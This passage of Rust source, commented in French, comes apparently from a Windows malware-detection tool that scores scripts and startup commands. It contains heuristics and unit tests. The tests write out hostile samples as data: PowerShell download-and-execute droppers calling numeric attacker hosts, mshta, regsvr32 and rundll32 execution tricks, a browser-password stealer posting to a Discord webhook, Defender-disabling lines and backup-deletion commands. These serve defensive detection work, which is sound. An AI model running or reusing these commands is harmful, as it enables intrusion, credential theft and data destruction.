    let readable = text.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count();
    (text.len() >= 16 && readable * 10 >= text.chars().count() * 9).then_some(text)
}

/// Le mot est-il là, sans être un morceau d'un mot plus long ?
fn whole(text: &str, word: &str) -> bool {
    let bytes = text.as_bytes();
    let inner = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let open = word.as_bytes().last().is_some_and(|l| inner(*l));
    text.match_indices(word).any(|(i, _)| (i == 0 || !inner(bytes[i - 1])) && (!open || bytes.get(i + word.len()).is_none_or(|b| !inner(*b))))
}

/// Un des mots est-il dans le texte ? Les plus courts doivent y être entiers : « confirm »
/// ne contient pas la commande « irm », ni « libcurl » la commande « curl ».
fn any(text: &str, words: &[&str]) -> bool {
    words.iter().any(|w| if w.len() <= 5 { whole(text, w) } else { text.contains(w) })
}

/// Adresse internet faite de chiffres : pas de nom de site, donc rien de vérifiable.
fn bare_address(text: &str) -> bool {
    text.match_indices("://").any(|(i, _)| {
        let host: &str = text[i + 3..].split(['/', ':', '"', '\'', ' ']).next().unwrap_or("");
        let parts: Vec<u32> = host.split('.').filter(|p| !p.is_empty() && p.len() <= 3 && p.bytes().all(|b| b.is_ascii_digit())).filter_map(|p| p.parse().ok()).collect();
        // Le PC lui-même ou le réseau de la maison : cela ne mène pas chez un inconnu.
        let home = matches!(parts[..], [127 | 0 | 10, ..] | [192, 168, ..] | [169, 254, ..] | [172, 16..=31, ..]);
        host.split('.').count() == 4 && parts.len() == 4 && !home
    })
}

/// Découpe un texte en passages de quelques lignes qui se chevauchent de moitié, coupés entre
/// deux mots.
fn passages(t: &str) -> Vec<&str> {
    const SPAN: usize = 2000;
    let bytes = t.as_bytes();
    // La prochaine coupure propre : ni au milieu d'un mot, ni au milieu d'une lettre.
    let cut = |at: usize| {
        let mut i = at.min(bytes.len());
        let limit = (i + 64).min(bytes.len());
        while i < limit && (bytes[i].is_ascii_alphanumeric() || bytes[i] >= 0x80) {
            i += 1;
        }
        while !t.is_char_boundary(i) {
            i += 1;
        }
        i
    };
    let mut out = Vec::new();
    let mut start = 0;
    loop {
        let end = cut(start + SPAN);
        out.push(&t[start..end]);
        if end >= bytes.len() {
            return out;
        }
        start = cut(start + SPAN / 2);
    }
}

// Les mots guettés dans les scripts sont brouillés dans le programme, comme les marques : en
// clair, ils feraient passer l'Optimiseur pour ce qu'il cherche.

fn downloads() -> [&'static str; 17] {
    [
        word!("downloadstring"), word!("downloadfile"), word!("downloaddata"), word!("invoke-webrequest"), "iwr ", word!("invoke-restmethod"), "irm ", word!("start-bitstransfer"),
        word!("bitsadmin"), word!("net.webclient"), word!("msxml2.xmlhttp"), word!("msxml2.serverxmlhttp"), word!("winhttp.winhttprequest"), word!("urldownloadtofile"),
        word!("-urlcache"), "curl ", "curl.exe",
    ]
}

fn in_memory() -> [&'static str; 7] {
    ["iex", word!("invoke-expression"), word!("reflection.assembly"), word!("frombase64string"), word!("scriptblock]::create"), word!("invoke-command"), ".invoke("]
}

fn stays() -> [&'static str; 9] {
    [
        word!(r"currentversion\run"), word!("schtasks /create"), word!("schtasks.exe /create"), word!("register-scheduledtask"), word!("new-scheduledtask"),
        word!(r"\start menu\programs\startup"), "sc create", "new-service", word!(r"winlogon\shell"),
    ]
}

/// Indices dans le texte d'un script, ou dans les arguments d'une commande.
pub fn script(text: &str) -> Vec<Clue> {
    script_at(text, true)
}

fn script_at(text: &str, deeper: bool) -> Vec<Clue> {
    let t = tidy(text);
    let mut out = Vec::new();
    // Des commandes qui s'en prennent aux protections.
    let off = [
        word!("disablerealtimemonitoring"), word!("disableantispyware"), word!("disablebehaviormonitoring"), word!("disableioavprotection"), word!("stop windefend"),
        word!("delete windefend"), word!("-removedefinitions"),
    ];
    if any(&t, &off) || (t.contains(word!("set-mppreference")) && t.contains("disable")) {
        out.push(trick(50, "Cherche à couper l'antivirus de Windows"));
    } else if t.contains(word!("add-mppreference")) && t.contains("exclusion") {
        out.push(clue(35, "Ajoute une exception à l'antivirus, pour qu'il ne regarde plus un dossier ou un programme"));
    }
    if (t.contains(word!("vssadmin")) && t.contains(word!("delete shadows"))) || t.contains(word!("shadowcopy delete")) || t.contains(word!("wbadmin delete")) || (t.contains("bcdedit") && t.contains(word!("recoveryenabled no"))) {
        out.push(trick(55, "Efface les sauvegardes de Windows : c'est ce que fait un rançongiciel avant de bloquer les fichiers"));
    }
    if (t.contains("netsh") && t.contains("firewall") && (t.contains("state off") || t.contains("opmode disable"))) || t.contains(word!("set-netfirewallprofile -enabled false")) {
        out.push(clue(35, "Coupe le pare-feu de Windows"));
    }
    if any(&t, &[word!("disabletaskmgr"), word!("disableregistrytools"), word!("disablecmd")]) {
        out.push(clue(40, "Bloque le Gestionnaire des tâches ou l'éditeur du registre, pour empêcher de l'arrêter"));
    }
    if t.contains(word!("wevtutil cl")) || t.contains(word!("clear-eventlog")) {
        out.push(clue(30, "Efface les journaux de Windows"));
    }
    let stores = [word!("login data"), word!("cookies.sqlite"), word!("logins.json"), word!("wallet.dat")];
    if any(&t, &stores) && any(&t, &[word!("discord.com/api/webhooks"), word!("discordapp.com/api/webhooks"), word!("api.telegram.org/bot")]) {
        out.push(trick(60, "Lit les mots de passe enregistrés dans les navigateurs et les envoie ailleurs"));
    }
    // Télécharger, exécuter sans rien poser sur le disque, cacher la fenêtre, s'installer. Un
    // gros programme contient de tout, éparpillé : ces traits ne comptent que réunis dans un
    // même passage de quelques lignes, comme dans un piège.
    let (downloads, in_memory, stays) = (downloads(), in_memory(), stays());
    let prefix = |word: &str, full: &str, least: usize| word.len() >= least && full.starts_with(word);
    let coded = |word: &str| {
        let w = word.trim_matches(['"', '\'']);
        w.len() >= 32 && w.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
    };
    let shell = t.contains(word!("wscript.shell"));
    let console = t.starts_with("--headless") || t.contains("conhost --headless") || t.contains("conhost.exe --headless");
    let (mut fetches, mut encodes, mut hides, mut veils, mut installs, mut bare) = (false, false, false, false, false, false);
    if any(&t, &downloads) || any(&t, &in_memory) || t.contains(" -e") {
        for passage in passages(&t) {
            let words: Vec<&str> = passage.split(' ').collect();
            let downloads = any(passage, &downloads);
            let in_memory = any(passage, &in_memory);
            let encoded = words.windows(2).any(|w| (prefix(w[0], word!("-encodedcommand"), 2) || w[0] == "-ec") && coded(w[1]));
            let hidden = words.windows(2).any(|w| prefix(w[0], "-windowstyle", 2) && (w[1].starts_with('h') || w[1] == "1"))
                || any(passage, &["windowstyle=hidden", "vbhide", "createnowindow"])
                || (console && passage.contains("--headless"))
                || (shell && passage.contains(".run") && (passage.contains(", 0") || passage.contains(",0")));
            fetches |= downloads && in_memory;
            encodes |= encoded;
            hides |= hidden && (downloads || encoded);
            veils |= hidden && in_memory;
            installs |= any(passage, &stays) && (downloads || encoded);
            bare |= bare_address(passage) && (downloads || in_memory);
        }
    }
    if fetches {
        out.push(clue(25, "Télécharge du code sur internet et l'exécute aussitôt, sans rien enregistrer"));
    }
    if encodes {
        out.push(clue(20, "Lance une commande codée, illisible à l'œil"));
    }
    // Cacher sa fenêtre pour télécharger ou pour lancer une commande codée : un piège. Pour
    // exécuter du code déjà sur place, des scripts d'administration honnêtes le font aussi.
    if hides || veils {
        out.push(clue(if hides { 30 } else { 20 }, "Fait tout ça en cachant sa fenêtre"));
    }
    if installs {
        out.push(clue(20, "S'installe pour revenir à chaque démarrage"));
    }
    if bare {
        out.push(clue(20, "Va chercher son contenu à une adresse faite de chiffres, sans nom de site"));
    }
    // Un gros script de site web en contient quelques-uns ; un script brouillé en est fait.
    let letters = t.matches("[char]").count() + t.matches("chr(").count() + t.matches("chrw(").count();
    let codes = t.matches("fromcharcode").count();
    if (letters >= 20 && letters * 1000 >= t.len()) || (codes >= 8 && codes * 1500 >= t.len()) {
        out.push(clue(25, "Son texte est écrit lettre par lettre pour être illisible"));
    }
    // Ce qui est caché dans un mot codé se juge comme le reste, une seule fois.
    if deeper {
        let quotes = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')');
        for inner in text.split(quotes).filter_map(hidden_text).take(4) {
            for c in script_at(&inner, false) {
                if !out.iter().any(|o| o.text == c.text) {
                    out.push(c);
                }
            }
        }
    }
    out
}

/// Sépare une ligne de commande : le programme, puis ses arguments.
pub fn split_command(command: &str) -> (String, String) {
    let c = command.trim();
    if let Some(rest) = c.strip_prefix('"') {
        let (program, args) = rest.split_once('"').unwrap_or((rest, ""));
        return (program.to_owned(), args.trim().to_owned());
    }
    // Un simple nom d'outil s'arrête au premier espace.
    let first = c.split(' ').next().unwrap_or(c);
    if !first.contains(['\\', '/']) {
        return (first.to_owned(), c[first.len()..].trim().to_owned());
    }
    let low = c.to_lowercase();
    // Un chemin sans guillemets peut contenir des espaces : il s'arrête à son extension.
    let end = [".exe", ".com", ".bat", ".cmd", ".scr"].iter().filter_map(|e| low.match_indices(e).map(|(i, _)| i + e.len()).find(|&i| low[i..].chars().next().is_none_or(|n| n == ' ' || n == '"' || n == ','))).min();
    match end.or_else(|| c.find(' ')) {
        Some(i) if c.is_char_boundary(i) => (c[..i].to_owned(), c[i..].trim().to_owned()),
        _ => (c.to_owned(), String::new()),
    }
}

/// Nom court d'un programme : « C:\Windows\System32\CMD.EXE » → « cmd ».
pub fn tool(program: &str) -> String {
    let name = program.rsplit(['\\', '/']).next().unwrap_or(program).to_lowercase();
    name.strip_suffix(".exe").unwrap_or(&name).to_owned()
}

/// Dossiers où n'importe quel programme peut écrire sans demander.
pub fn loose(text: &str) -> bool {
    let t = text.to_lowercase();
    any(&t, &[r"\appdata\", r"\temp\", r"\tmp\", r"\users\public\", r"\downloads\", "$recycle.bin", "%temp%", "%tmp%", "%appdata%", "%localappdata%", "%public%"])
}

/// Indices dans une commande lancée toute seule : démarrage, tâche planifiée, service, raccourci.
pub fn command(command: &str) -> Vec<Clue> {
    let (program, args) = split_command(command);
    let (tool, a) = (tool(&program), tidy(&args));
    let web = a.contains("http://") || a.contains("https://") || a.contains("ftp://") || a.contains("\\\\");
    let mut out = Vec::new();
    match tool.as_str() {
        "powershell" | "pwsh" | "cmd" | "conhost" | "forfiles" | "wmic" | "schtasks" => {
            out = script(&args);
            // « cmd /c mshta … » : la commande cachée derrière se juge aussi.
            if let Some((_, inner)) = a.split_once("/c ").or_else(|| a.split_once("/k ")).or_else(|| a.split_once("--headless ")).or_else(|| a.split_once("start /min ")).or_else(|| a.split_once("start /b ")) {
                let inner = inner.trim_start_matches("start ").trim_start_matches("/min ").trim_start_matches("/b ").trim_start_matches("\"\" ");
                if !inner.is_empty() && inner != a {
                    for c in self::command(inner) {
                        if !out.iter().any(|o| o.text == c.text) {
                            out.push(c);
                        }
                    }
                }
            }
        }
        "mshta" => {
            if web || a.contains("javascript:") || a.contains("vbscript:") {
                out.push(trick(65, "Exécute du code venu d'internet à travers un outil de Windows (mshta), pour passer inaperçu"));
            } else if loose(&a) {
                out.push(clue(40, "Lance une page-programme (.hta) rangée dans un dossier temporaire"));
            }
        }
        "rundll32" => {
            if a.contains("javascript:") || a.contains("vbscript:") || a.contains("mshtml") {
                out.push(trick(65, "Exécute du code caché à travers un outil de Windows (rundll32)"));
            } else if loose(&a) {
                out.push(clue(35, "Charge un morceau de programme rangé dans un dossier que n'importe qui peut modifier"));
            }
        }
        "regsvr32" => {
            if a.contains("scrobj") || a.contains("/i:http") || (a.contains("/i:") && web) {
                out.push(trick(65, "Exécute du code venu d'internet à travers un outil de Windows (regsvr32)"));
            } else if loose(&a) {
                out.push(clue(35, "Charge un morceau de programme rangé dans un dossier que n'importe qui peut modifier"));
            }
        }
        "wscript" | "cscript" => {
            if a.contains("//e:") {
                out.push(trick(45, "Exécute comme un script un fichier qui n'en porte pas l'extension"));
            }
            if loose(&a) {
                out.push(clue(35, "Lance un script rangé dans un dossier temporaire"));
            }
        }
        "certutil" if a.contains("urlcache") || a.contains("-decode") || a.contains("/decode") => {
            out.push(clue(45, "Détourne un outil de Windows (certutil) pour télécharger ou décoder un fichier"));
        }
        "bitsadmin" if a.contains("/transfer") || a.contains("/addfile") => {
            out.push(clue(40, "Télécharge un fichier en arrière-plan avec un outil de Windows (bitsadmin)"));
        }
        "msiexec" if web => out.push(clue(50, "Installe un programme pris directement sur internet, sans rien montrer")),
        _ => {}
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn weight(clues: &[Clue]) -> u32 {
        rate(clues, Trust::Unsigned)
    }

    /// Code un texte comme PowerShell l'attend après « -enc ».
    fn encode(text: &str) -> String {
        const LETTERS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let n = (chunk[0] as u32) << 16 | (*chunk.get(1).unwrap_or(&0) as u32) << 8 | *chunk.get(2).unwrap_or(&0) as u32;
            for i in 0..4 {
                out.push(if i <= chunk.len() { LETTERS[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' });
            }
        }
        out
    }

    #[test]
    fn names_that_lie() {
        assert_eq!(weight(&name("facture.pdf.exe")), 55);
        assert_eq!(weight(&name("Photo de vacances.JPG.scr")), 55);
        assert_eq!(weight(&name("notes.txt.vbs")), 55);
        assert_eq!(weight(&name("archive.zip.exe")), 55);
        assert!(weight(&name("rapport\u{202E}fdp.exe")) >= 60);
        assert!(weight(&name("releve.pdf            .exe")) >= 100);
        for honest in ["setup.exe", "archive.tar.gz", "jquery.min.js", "logo.png.js", "Mon CV.pdf.lnk", "photo.jpg", "v1.2.3.exe", "node.exe", "a.b.c.dll", "rapport.final.pdf", ".exe", "sans extension", "Windows.Data.Pdf.dll", "Outil.Csv.sys"] {
            assert!(name(honest).is_empty(), "{honest}");
        }
        // Un nom qui ment reste un piège même signé.
        assert_eq!(rate(&name("facture.pdf.exe"), Trust::Windows), 55);
        assert_eq!(rate(&name("facture.pdf.exe"), Trust::Signed), 55);
        assert_eq!((extension("A.TXT "), extension("rien"), sort("lnk"), sort("exe"), sort("ps1"), sort("zip"), sort("docm"), sort("png"), sort("")), ("txt".into(), String::new(), Sort::Link, Sort::Program, Sort::Script, Sort::Archive, Sort::Office, Sort::Plain, Sort::Other));
    }

    #[test]
    fn names_stolen_from_windows() {
        for stolen in ["svchost.exe", "SVCHOST.EXE", "lsass.exe", "taskhostw.exe", "RuntimeBroker.exe", "cmd.exe"] {
            assert_eq!(masquerade(stolen).map(|c| c.weight), Some(60), "{stolen}");
        }
        for near in ["svch0st.exe", "scvhost.exe", "svhost.exe", "svchosts.exe", "Isass.exe", "1sass.exe", "csrss5.exe".replace("5.", ".").replace("csrss", "c5rss").as_str(), "expl0rer.exe", "exp1orer.exe", "explorrer.exe", "rundII32.exe", "winIogon.exe", "conhosts.exe", "smss5.exe".replace("5.", ".").replace("smss", "sms5").as_str()] {
            let c = masquerade(near);
            assert_eq!(c.as_ref().map(|c| (c.weight, c.trick)), Some((55, true)), "{near}");
        }
        for honest in ["explorateur.exe", "service.exe", "comhost.dll", "svchost.dll", "host.exe", "chrome.exe", "gestionnaire.exe", "optimiseur.exe", "explorer++.exe", "iexplore.exe", "launcher.exe", "console.exe", "winlog.exe", "cmder.exe", "sass.exe", "dll.exe", "taskhost"] {
            assert_eq!(masquerade(honest), None, "{honest}");
        }
        assert!(one_typo("abc", "abd") && one_typo("abc", "ab") && one_typo("abc", "acb") && one_typo("abc", "xabc") && !one_typo("abc", "abc") && !one_typo("abc", "cba") && !one_typo("abc", "abcde"));
    }

    #[test]
    fn scripts_that_hide_what_they_do() {
        let dropper = "powershell -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\"";
        assert!(weight(&script(dropper)) >= 75, "{:?}", script(dropper));
        // La même chose, coupée par des signes pour tromper une recherche simple.
        assert!(weight(&script("po^wer^shell -w hidden i`ex (iwr http://exemple.test/a)")) >= 55);
        let killer = "Set-MpPreference -DisableRealtimeMonitoring $true\nvssadmin delete shadows /all /quiet";
        let found = script(killer);
        assert!(weight(&found) >= 100 && found.iter().all(|c| c.trick), "{found:?}");
        assert_eq!(weight(&script("Add-MpPreference -ExclusionPath C:\\jeux")), 35);
        assert_eq!(weight(&script("netsh advfirewall set allprofiles state off")), 35);
        assert_eq!(weight(&script("reg add HKCU\\...\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 1")), 40);
        // Le code est caché dans un mot codé : il est décodé puis jugé.
        let secret = format!("powershell.exe -WindowStyle hidden -EncodedCommand {}", encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/x')"));
        let found = script(&secret);
        assert!(weight(&found) == DANGER - 1 && found.iter().any(|c| c.text.contains("adresse faite de chiffres")), "{found:?}");
        let stealer = "$p = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"; irm https://discord.com/api/webhooks/1/abc -Method Post -InFile $p";
        assert!(weight(&script(stealer)) >= 60);
        let unreadable = (0..30).map(|i| format!("[char]{}", 65 + i)).collect::<Vec<_>>().join("+");
        assert_eq!(weight(&script(&unreadable)), 25);
        // Ce que font les scripts honnêtes ne doit pas alerter tout seul.
        for honest in [
            "@echo off\necho Bonjour\npause",
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\outils\\sauvegarde.ps1",
            "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://exemple.test/install.ps1'))",
            "curl -L https://exemple.test/outil.zip -o outil.zip\ntar -xf outil.zip",
            "Invoke-WebRequest https://exemple.test/a.zip -OutFile a.zip",
            "schtasks /create /tn Sauvegarde /tr C:\\outils\\sauvegarde.bat /sc daily",
            "Get-MpPreference | Select ExclusionPath",
            "npm install && npm run build",
        ] {
            assert!(weight(&script(honest)) < CHECK, "{honest} {:?}", script(honest));
        }
        assert_eq!(hidden_text("trop court"), None);
        assert_eq!(hidden_text(&encode("Write-Host 'bonjour tout le monde'")).as_deref(), Some("Write-Host 'bonjour tout le monde'"));
        assert_eq!(hidden_text("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"), None);
    }

    #[test]
    fn commands_that_launch_themselves() {
        let bad = [
            "mshta http://exemple.test/x.hta",
            "mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")",
            "C:\\Windows\\System32\\rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)",
            "regsvr32 /s /n /u /i:http://exemple.test/a.sct scrobj.dll",
            "cmd.exe /c start /min mshta https://exemple.test/a",
            "\"C:\\Windows\\System32\\cmd.exe\" /c powershell -w hidden -c \"iex (irm http://203.0.113.7/a)\"",
        ];
        for c in bad {
            assert!(weight(&command(c)) >= SUSPECT, "{c} {:?}", command(c));
        }
        let odd = [
            "wscript.exe \"C:\\Users\\moi\\AppData\\Local\\Temp\\a.vbs\"",
            "rundll32.exe C:\\Users\\Public\\x.dll,Start",
            "certutil -urlcache -split -f http://exemple.test/a.exe a.exe",
            "bitsadmin /transfer job https://exemple.test/a.exe C:\\a.exe",
            "msiexec /q /i https://exemple.test/a.msi",
            "wscript //e:jscript C:\\outils\\photo.jpg",
        ];
        for c in odd {
            let w = weight(&command(c));
            assert!((CHECK..=75).contains(&w), "{c} {w}");
        }
        for honest in [
            "\"C:\\Program Files\\App\\app.exe\" --minimized",
            "C:\\Program Files\\Sans Guillemets\\app.exe /tray",
            "C:\\Windows\\System32\\rundll32.exe shell32.dll,Control_RunDLL",
            "rundll32.exe \"C:\\Program Files\\Pilote\\aide.dll\",Entree",
            "wscript.exe \"C:\\Program Files\\App\\lance.vbs\"",
            "cmd /c start \"\" \"C:\\Program Files\\App\\app.exe\"",
            "powershell -WindowStyle Hidden -File C:\\outils\\tache.ps1",
            "regsvr32 /s C:\\Windows\\System32\\quartz.dll",
            "msiexec /i C:\\installeurs\\app.msi",
            "certutil -hashfile a.iso SHA256",
            "",
        ] {
            assert_eq!(weight(&command(honest)), 0, "{honest} {:?}", command(honest));
        }
        assert_eq!(split_command("\"C:\\a b\\c.exe\" -x \"y z\""), ("C:\\a b\\c.exe".into(), "-x \"y z\"".into()));
        assert_eq!(split_command("C:\\a b\\c.exe -x"), ("C:\\a b\\c.exe".into(), "-x".into()));
        assert_eq!(split_command("C:\\a.exe.config\\c.exe -x"), ("C:\\a.exe.config\\c.exe".into(), "-x".into()));
        assert_eq!(split_command("outil arg"), ("outil".into(), "arg".into()));
        assert_eq!(split_command("  seul  "), ("seul".into(), String::new()));
        assert_eq!((tool("C:\\Windows\\System32\\CMD.EXE"), tool("pwsh"), tool("a/b/Outil.exe")), ("cmd".into(), "pwsh".into(), "outil".into()));
        assert!(loose("C:\\Users\\x\\AppData\\Roaming\\a.exe") && loose("%TEMP%\\a.exe") && !loose("C:\\Program Files\\a.exe"));
    }

    #[test]
    fn a_signature_weighs_on_the_total() {
        let found = [clue(40, "a"), clue(20, "b"), trick(55, "c")];
        assert_eq!((rate(&found, Trust::Unsigned), rate(&found, Trust::Broken), rate(&found, Trust::Unknown)), (100, 100, 100));
        assert_eq!((rate(&found, Trust::Signed), rate(&found, Trust::Windows)), (55 + 12 + 6, 55));
        assert_eq!((level(0), level(29), level(30), level(59), level(60), level(89), level(90), level(100)), (None, None, Some(Level::Check), Some(Level::Check), Some(Level::Suspect), Some(Level::Suspect), Some(Level::Danger), Some(Level::Danger)));
        assert!(Level::Danger > Level::Suspect && Level::Suspect > Level::Check);
        // Une pile de petits indices ne fait jamais un « dangereux » ; une preuve forte ou une tromperie, si.
        let pile = [clue(40, "a"), clue(30, "b"), clue(30, "c"), clue(20, "d")];
        assert_eq!((rate(&pile, Trust::Unsigned), rate(&[clue(40, "a"), clue(65, "b")], Trust::Unsigned), rate(&[clue(60, "a"), trick(30, "b")], Trust::Unsigned)), (89, 100, 90));
        // Un programme signé par un éditeur connu n'est jamais signalé sur son seul contenu.
        assert_eq!((rate(&pile, Trust::Signed), rate(&[clue(100, "a"), clue(100, "b")], Trust::Signed), rate(&[clue(100, "a"), trick(30, "b")], Trust::Signed)), (29, 29, 59));
        // Un programme compressé, seul, ne suffit pas à alerter.
        let upx = crate::pe::tests::build(&[("UPX0", vec![0; 600], true), ("UPX1", crate::pe::tests::noise(40_000, 1), true)], &[("KERNEL32.dll", &["LoadLibraryA", "GetProcAddress"])], false);
        let found = program(&crate::pe::parse(&upx, upx.len() as u64).unwrap(), upx.len() as u64);
        assert!(found.len() == 1 && weight(&found) < CHECK && found[0].text.contains("UPX"));
        let plain = crate::pe::tests::plain();
        assert!(program(&crate::pe::parse(&plain, plain.len() as u64).unwrap(), plain.len() as u64).is_empty());
    }

    fn wide(text: &str) -> Vec<u8> {
        text.encode_utf16().flat_map(u16::to_le_bytes).collect()
    }

    /// Les chaînes d'essai restent brouillées dans le programme d'essai : en clair et toutes
    /// ensemble, un antivirus le prendrait pour ce qu'elles décrivent.
    macro_rules! marks {
        ($($text:literal),* $(,)?) => { [$(crate::hidden!($text)),*] };
    }

    const PROGRAM: Body = Body::Program { dotnet: false };

    fn read(parts: &[String], body: Body) -> Vec<Clue> {
        content(&Hits::of(parts.join("\0").as_bytes()), body)
    }

    fn w(parts: &[String], body: Body) -> u32 {
        weight(&read(parts, body))
    }

    #[test]
    fn what_a_signature_recognised_weighs() {
        let k = |class| Known { class, name: "exemple".into(), list: "Elastic" };
        let one = |class, loose| [known(&k(class), loose)];
        // Reconnu pour de bon : aucune signature d'éditeur ne l'excuse.
        for trust in [Trust::Unsigned, Trust::Signed, Trust::Windows] {
            assert_eq!(level(rate(&one(Class::Malware, false), trust)), Some(Level::Danger));
            assert_eq!(level(rate(&one(Class::Trial, false), trust)), Some(Level::Danger));
            assert_eq!(level(rate(&one(Class::Likely, false), trust)), Some(Level::Suspect));
            assert_eq!(level(rate(&one(Class::Cert, false), trust)), Some(Level::Suspect));
        }
        // Un outil d'attaque ou un logiciel envahissant : à regarder, sauf si un éditeur connu en répond.
        assert_eq!((level(rate(&one(Class::Tool, false), Trust::Unsigned)), level(rate(&one(Class::Tool, false), Trust::Signed))), (Some(Level::Suspect), None));
        assert_eq!((level(rate(&one(Class::Unwanted, false), Trust::Unsigned)), level(rate(&one(Class::Unwanted, false), Trust::Signed))), (Some(Level::Check), None));
        // Un pilote vulnérable : rien à dire chez le logiciel qui l'a installé, à regarder s'il traîne dans un dossier ouvert à tous.
        assert_eq!((level(rate(&one(Class::Driver, false), Trust::Signed)), level(rate(&one(Class::Driver, false), Trust::Unsigned))), (None, None));
        assert_eq!((level(rate(&one(Class::Driver, true), Trust::Signed)), level(rate(&one(Class::Driver, true), Trust::Windows))), (Some(Level::Check), Some(Level::Check)));
        assert_eq!(level(rate(&one(Class::Weak, true), Trust::Unsigned)), None);
        assert!(one(Class::Malware, false)[0].text.contains("exemple (liste Elastic)"));
    }

    #[test]
    fn a_thief_is_told_from_a_cleaner() {
        let browsers = marks![r"\Google\Chrome\User Data", r"\Microsoft\Edge\User Data", r"\BraveSoftware\Brave-Browser", r"\Opera Software\Opera Stable", r"\Login Data", r"\Web Data", "logins.json", "key4.db"];
        // Un nettoyeur connaît les mêmes dossiers : sans rien pour emporter le butin, ce n'est pas une alerte.
        let cleaner = read(&browsers, PROGRAM);
        assert!(weight(&cleaner) < CHECK && cleaner.len() == 1 && cleaner[0].text.starts_with("Connaît l'emplacement"), "{cleaner:?}");
        // Les mêmes, avec de quoi ranger le butin et l'envoyer : le portrait d'un voleur.
        let mut all = browsers.to_vec();
        all.extend(marks![r"\Kometa\User Data", r"\Orbitum\User Data", "wallet.dat", r"\Ethereum\keystore", "exodus.wallet", "nkbihfbeogaeaoehlefnkodbefgpgknn", "ejbalbakoplchlghecdalmeeeajnimhm"]);
        all.extend(marks!["passwords.txt", "cookies.txt", "autofill.txt", "system info.txt", "https://discord.com/api/webhooks/1/abc", "api.ipify.org", "ip-api.com"]);
        all.extend(marks![r"discord\Local Storage\leveldb", r"\Telegram Desktop\tdata", r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}"]);
        let thief = read(&all, PROGRAM);
        assert_eq!(level(weight(&thief)), Some(Level::Danger), "{thief:?}");
        assert!(thief[0].text.contains("navigateurs") && thief[0].text.contains("portefeuilles") && thief[0].text.contains("Discord") && thief[0].text.contains("envoyer ailleurs"), "{thief:?}");
        // Écrit sur deux octets par lettre, comme dans un programme .NET : pareil.
        let mut data = Vec::new();
        for part in &all {
            data.extend(wide(part));
            data.extend([0, 0]);
        }
        assert_eq!(content(&Hits::of(&data), Body::Program { dotnet: true }), thief);
        // Un éditeur connu en répond : son contenu seul ne le fait pas signaler.
        assert!(rate(&thief, Trust::Signed) < CHECK);
        // Un navigateur, ou un gestionnaire de mots de passe : des cibles et rien d'autre.
        assert!(w(&marks![r"\Google\Chrome\User Data", r"\Login Data", "wallet.dat"], PROGRAM) < CHECK);
        assert!(read(&marks!["un texte", "sans rien", "https://exemple.fr/page"], PROGRAM).is_empty());
    }

    #[test]
    fn what_a_program_carries_gives_it_away() {
        // Familles connues et outils d'attaque.
        assert_eq!(w(&marks!["AsyncMutex_6SI8OkPnk"], PROGRAM), 65);
        let two = marks!["AsyncRAT", "DcRatMutex_qwqdanchun"];
        assert_eq!(w(&two, PROGRAM), 85);
        assert!(read(&two, PROGRAM)[0].text.contains("AsyncRAT, DcRat"));
        assert_eq!((w(&marks!["sekurlsa::logonpasswords"], PROGRAM), w(&marks!["mimikatz", "sekurlsa::", "SharpHound"], PROGRAM)), (45, 60));
        // Un nom tout nu pèse moins qu'une marque précise ; une liste de noms n'est qu'une liste.
        assert_eq!((w(&marks!["FormBook"], PROGRAM), w(&marks!["FormBook", "Rhadamanthys"], PROGRAM), w(&marks!["mimikatz", "SharpHound"], PROGRAM)), (40, 50, 35));
        assert_eq!(w(&marks!["FormBook", "Rhadamanthys", "LokiBot", "Azorult", "mimikatz", "SharpHound", "LaZagne", "pypykatz"], PROGRAM), 0);
        // Dans un document ou une archive, les mêmes mots ne sont qu'un texte qui en parle.
        assert_eq!((w(&two, Body::Document), w(&two, Body::Page), w(&two, Body::Other), w(&two, Body::Classes)), (0, 0, 0, 0));
        // Rançongiciel : une commande ne dit rien, les sauvegardes effacées puis le message ne laissent plus de doute.
        assert_eq!(w(&marks!["vssadmin delete shadows"], PROGRAM), 20);
        let ransom = read(&marks!["vssadmin delete shadows /all /quiet", "bcdedit /set {default} recoveryenabled no", "Your files have been encrypted", "How to decrypt", "send bitcoin", "decryption key"], PROGRAM);
        assert!(weight(&ransom) >= DANGER, "{ransom:?}");
        // Un éditeur connu en répond (un logiciel de sauvegarde, par exemple) : pas de signalement.
        assert!(rate(&ransom, Trust::Signed) < CHECK);
        // Un script est déjà jugé sur ses commandes : pas deux fois.
        assert_eq!(w(&marks!["vssadmin delete shadows /all", "wbadmin delete catalog"], Body::Script), 0);
        // Mineur, antivirus coupé, contrôle des scripts aveuglé.
        let miner = marks!["stratum+tcp://", "xmrig", "donate-level", "randomx", "nicehash"];
        assert_eq!((w(&miner[..3], PROGRAM), w(&miner, PROGRAM)), (25, 50));
        assert_eq!(w(&marks!["Add-MpPreference", "-ExclusionPath", "Set-MpPreference", "DisableRealtimeMonitoring"], PROGRAM), 55);
        assert!(read(&marks!["AmsiUtils", "amsiInitFailed"], Body::Script).iter().any(|c| c.trick && c.weight == 55));
        assert_eq!(w(&marks!["amsi.dll", "AmsiScanBuffer"], PROGRAM), 0);
